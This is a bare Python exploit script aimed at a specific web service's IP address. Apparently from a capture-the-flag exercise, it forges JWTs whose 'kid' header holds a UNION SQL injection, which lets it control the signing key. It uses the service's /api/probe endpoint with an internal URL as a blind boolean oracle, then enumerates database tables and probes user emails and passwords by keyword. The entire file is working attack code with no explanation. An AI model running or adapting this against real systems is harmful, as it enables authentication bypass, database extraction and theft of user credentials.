import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"
KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=4, sl=0.2):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=20) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.6)
        except Exception:
            time.sleep(0.6)
    raise RuntimeError("oracle failed")
t0=time.time()
print("alive", oracle("1=1"), oracle("1=0"), "dt", round(time.time()-t0,2), flush=True)
for name in ['users','signing_keys','rooms','decisions','invites','flags','config','notes','room','decisions_room','admin','backoffice']:
    try: print("table",name, oracle(f"SELECT count(*) FROM sqlite_master WHERE name='{name}'"), flush=True)
    except Exception as e: print("err",name,e,flush=True)
for kw in ['room','decision','board','backoffice','admin','operator','hq','chair','ceo','exec','staff','internal','continuum','localhost','local','seed','flag','secret','bypass','ctf','test','example','real']:
    try:
        e=oracle(f"SELECT count(*) FROM users WHERE email LIKE '%{kw}%'")
        p=oracle(f"SELECT count(*) FROM users WHERE password LIKE '%{kw}%'")
        print(f"kw {kw:12} email={e} pw={p}",flush=True)
    except Exception as ex: print("err kw",kw,ex,flush=True)
print("DONE",round(time.time()-t0,1))
